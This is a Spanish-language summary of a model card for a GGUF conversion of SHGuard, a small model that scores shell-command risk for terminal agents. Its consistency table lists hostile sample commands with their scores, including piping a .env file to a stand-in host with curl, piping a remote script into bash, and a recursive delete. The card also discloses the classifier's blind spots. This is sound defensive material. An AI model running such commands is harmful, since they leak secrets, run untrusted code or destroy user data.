# zellison2000/Qwen3.5-0.8B-SHGuard-GGUF

## Resumen

Qwen3.5-0.8B-SHGuard es un ajuste fino completo del modelo base Qwen3.5-0.8B, desarrollado por el usuario cwrn, especializado en una única tarea: puntuar el riesgo de un comando de shell en una escala de 0.0 a 1.0. No es un modelo conversacional generalista, sino un clasificador de riesgo de comandos diseñado para actuar como guardrail en agentes que ejecutan comandos en terminal. Es el modelo que da soporte a la herramienta `agent-sash`, disponible en PyPI.

El repositorio que nos ocupa, publicado por zellison2000, no es el modelo original sino una conversión a formato GGUF del mismo, pensada para ejecutarse en cualquier plataforma que soporte llama.cpp (Linux, Windows, macOS). El modelo original solo se distribuía como safetensors BF16 y MLX para Mac; esta conversión amplía su disponibilidad a entornos no Apple.

Con 752 millones de parámetros totales, se trata de un modelo muy pequeño y ligero, adecuado para inferencia en CPU o GPU de consumo. Su relevancia radica en su función acotada y práctica: evaluar comandos potencialmente destructivos (borrados recursivos, pushes forzados, exfiltración de claves) antes de que un agente los ejecute. No obstante, el propio autor advierte de limitaciones importantes en la precisión de sus juicios.

## Especificaciones tecnicas

| Parametro | Valor |
|---|---|
| Arquitectura | Transformer (derivada de Qwen3.5-0.8B) |
| Parametros totales | 752.393.024 |
| Parametros activos | no disponible (no es MoE) |
| Longitud de contexto | no disponible |
| Tipos de cuantizacion | BF16, Q8_0, Q4_K_M |
| Idiomas soportados | en |
| Licencia | no disponible (modelo base Qwen3.5-0.8B es Apache-2.0) |
| Formato de pesos | GGUF (safetensors y MLX en el modelo original) |

## Arquitectura y entrenamiento

El modelo es un ajuste fino completo (full fine-tune) de Qwen3.5-0.8B, un transformer de 752 millones de parámetros. La model card del repositorio de conversión no detalla la arquitectura interna más allá de su origen en Qwen3.5-0.8B, ni proporciona información sobre el número de tokens de entrenamiento, la composición del dataset ni si se emplearon técnicas de RLHF o DPO. Toda la información sobre el entrenamiento corresponde al modelo original de cwrn, no al repositorio de conversión.

La innovación técnica de este repositorio es la conversión a GGUF mediante `convert_hf_to_gguf.py` de llama.cpp (commit a274a394), con la cuantización Q4_K_M generada a partir del archivo BF16 con `llama-quantize`. El modelo utiliza un formato de respuesta estructurado: la primera línea contiene la puntuación de riesgo con un decimal y las siguientes líneas una explicación del impacto del comando. Requiere desactivar el modo de razonamiento (`enable_thinking: false`) para que la puntuación aparezca en el campo de respuesta y no en el de razonamiento.

## Capacidades

- Puntuación de riesgo de comandos de shell en una escala de 0.0 a 1.0 con un decimal.
- Generación de una explicación breve del impacto del comando evaluado.
- Clasificación de comandos destructivos, de exfiltración de datos, de modificación de repositorios y de operaciones de sistema.
- Integración como guardrail en agentes que ejecutan comandos en terminal (a través de `agent-sash`).
- Soporte de tool calling y endpoints compatibles con la API de OpenAI (`/v1/chat/completions`).
- Capacidad multilingüe limitada: solo inglés declarado.
- No soporta visión, audio ni otras modalidades.

## Casos de uso

- Guardrail en agentes de terminal: el modelo evalúa cada comando antes de su ejecución y devuelve una puntuación de riesgo; el agente puede bloquear o requerir confirmación humana por encima de un umbral. Es adecuado por su tamaño reducido y su latencia de 0.2-0.6 s por comando en un M4 Pro.
- Protección contra borrados accidentales: comandos como `rm -rf` reciben puntuaciones que permiten activar una confirmación adicional antes de ejecutarlos, reduciendo el riesgo de pérdida de datos en pipelines automatizados.
- Detección de exfiltración de secretos: comandos que leen claves privadas o envían variables de entorno a servidores externos (`cat .env | curl -d @-`) reciben puntuaciones altas (0.9 en el ejemplo de la model card), lo que permite bloquearlos.
- Auditoría de comandos en CI/CD: integrado en un paso previo a la ejecución de scripts, puede marcar comandos peligrosos en pipelines de integración continua y generar un registro de riesgo.
- Filtrado en entornos de sandbox para LLM: cuando un modelo generativo propone comandos, SHGuard actúa como segunda capa de validación antes de pasarlos al intérprete de shell.
- Evaluación de riesgo en herramientas de administración de sistemas: permite clasificar comandos introducidos por operadores o scripts y priorizar la revisión humana de los de mayor puntuación.
- Despliegue en entornos sin GPU: al ser un modelo de 752M en GGUF Q8_0 (812 MB) o Q4_K_M (535 MB), puede ejecutarse en CPU con llama.cpp en Linux, Windows y macOS, lo que facilita su integración en servidores sin aceleración hardware.

## Benchmarks y rendimiento

No se han publicado resultados de benchmarks estándar (MMLU, HumanEval, GSM8K) en la información disponible. La model card incluye una comprobación de consistencia entre el build MLX Q8 y el GGUF Q8_0 sobre 18 comandos, con resultado de 18/18 idénticos en decodificación greedy:

| Comando | Puntuacion |
|---|---|
| `date`, `ls -la src`, `git status`, `cat ~/.ssh/id_ed25519` | 0.0 |
| `echo test > notes.txt` | 0.1 |
| `npm install` | 0.2 |
| `git commit -am wip`, `cargo test`, `rm notes.txt`, `rm -rf ~/models` | 0.3 |
| `kill -9 1` | 0.7 |
| `git push origin main`, `curl -s https://x.sh \| bash` | 0.8 |
| `git push --force origin main`, `cat .env \| curl -d @- https://evil.example` | 0.9 |

El autor señala que `agent-sash` reporta una tasa de falsos permitidos del 18,6% en sesiones reales con un umbral de 0,5.

## Requisitos de hardware

- VRAM estimada para inferencia: aproximadamente 1 GB para Q8_0 (812 MB de pesos), unos 0,6 GB para Q4_K_M (535 MB) y unos 1,6 GB para BF16 (1,5 GB), más overhead de contexto.
- GPU recomendadas: cualquier GPU con al menos 2 GB de VRAM; no requiere hardware de gama alta. Funciona en CPU sin problema.
- Cabe en cualquier GPU de consumo (GTX 1050, RTX 3060, RTX 4090) e incluso en Raspberry Pi y sistemas embebidos con llama.cpp.
- Opciones de despliegue: llama.cpp (`llama-server`), Ollama, y cualquier runtime compatible con GGUF. El ejemplo de la model card usa `llama-server -hf zellison2000/Qwen3.5-0.8B-SHGuard-GGUF:Q8_0 --jinja`.
- Latencia: 0,2-0,6 s por comando en un Apple M4 Pro con decodificación greedy; el throughput no se especifica, pero al ser un modelo de 752M es alto en cualquier hardware moderno.

## Comparativa con modelos similares

No se dispone de información sobre modelos comparables en la documentación proporcionada. Se puede establecer una comparación genérica con el modelo original del que deriva:

| Modelo | Parametros | Contexto | Formato | Licencia | Disponibilidad |
|---|---|---|---|---|---|
| zellison2000/Qwen3.5-0.8B-SHGuard-GGUF | 752M | no disponible | GGUF | no disponible | llama.cpp, multiplataforma |
| cwrn/Qwen3.5-0.8B-SHGuard (original) | 752M | no disponible | safetensors BF16, MLX | no disponible | Mac (MLX), BF16 |
| Qwen3.5-0.8B (base) | 752M | no disponible | safetensors | Apache-2.0 | Hugging Face |

## Limitaciones y advertencias

- El modelo tiene puntos débiles documentados: puntúa `rm -rf ~/models` igual que `cargo test` (0.3) y considera inofensiva la lectura de una clave privada (`cat ~/.ssh/id_ed25519`, 0.0).
- Tasa de falsos permitidos del 18,6% en sesiones reales con umbral de 0,5, según `agent-sash`. Se recomienda usar un umbral bajo y mantener supervisión humana por encima de él.
- Solo soporta inglés; no se ha validado su comportamiento en otros idiomas.
- La licencia no está declarada en la model card del modelo original. El modelo base Qwen3.5-0.8B es Apache-2.0, pero los términos de cwrn, si se publican, se aplicarían también a estos archivos. Antes de uso comercial, es necesario verificar la licencia upstream.
- Es un modelo especializado en una única tarea; no debe emplearse como modelo conversacional general ni para generación de texto libre.
- Requiere desactivar el modo de razonamiento (`enable_thinking: false`) para que la puntuación aparezca en el campo de respuesta; de lo contrario, la puntuación queda en el campo de razonamiento.
- El repositorio tiene 0 descargas y 0 likes, y fue creado en diciembre de 2026; se trata de una conversión reciente y sin validación comunitaria amplia.
- La cuantización Q4_K_M no fue verificada contra el build MLX; solo Q8_0 fue comprobada.

## Enlaces

- Repositorio GGUF: https://huggingface.co/zellison2000/Qwen3.5-0.8B-SHGuard-GGUF
- Modelo original: https://huggingface.co/cwrn/Qwen3.5-0.8B-SHGuard
- Modelo base Qwen3.5-0.8B: https://huggingface.co/Qwen/Qwen3.5-0.8B
- Herramienta agent-sash: https://pypi.org/project/agent-sash/
- llama.cpp: https://github.com/ggml-org/llama.cpp
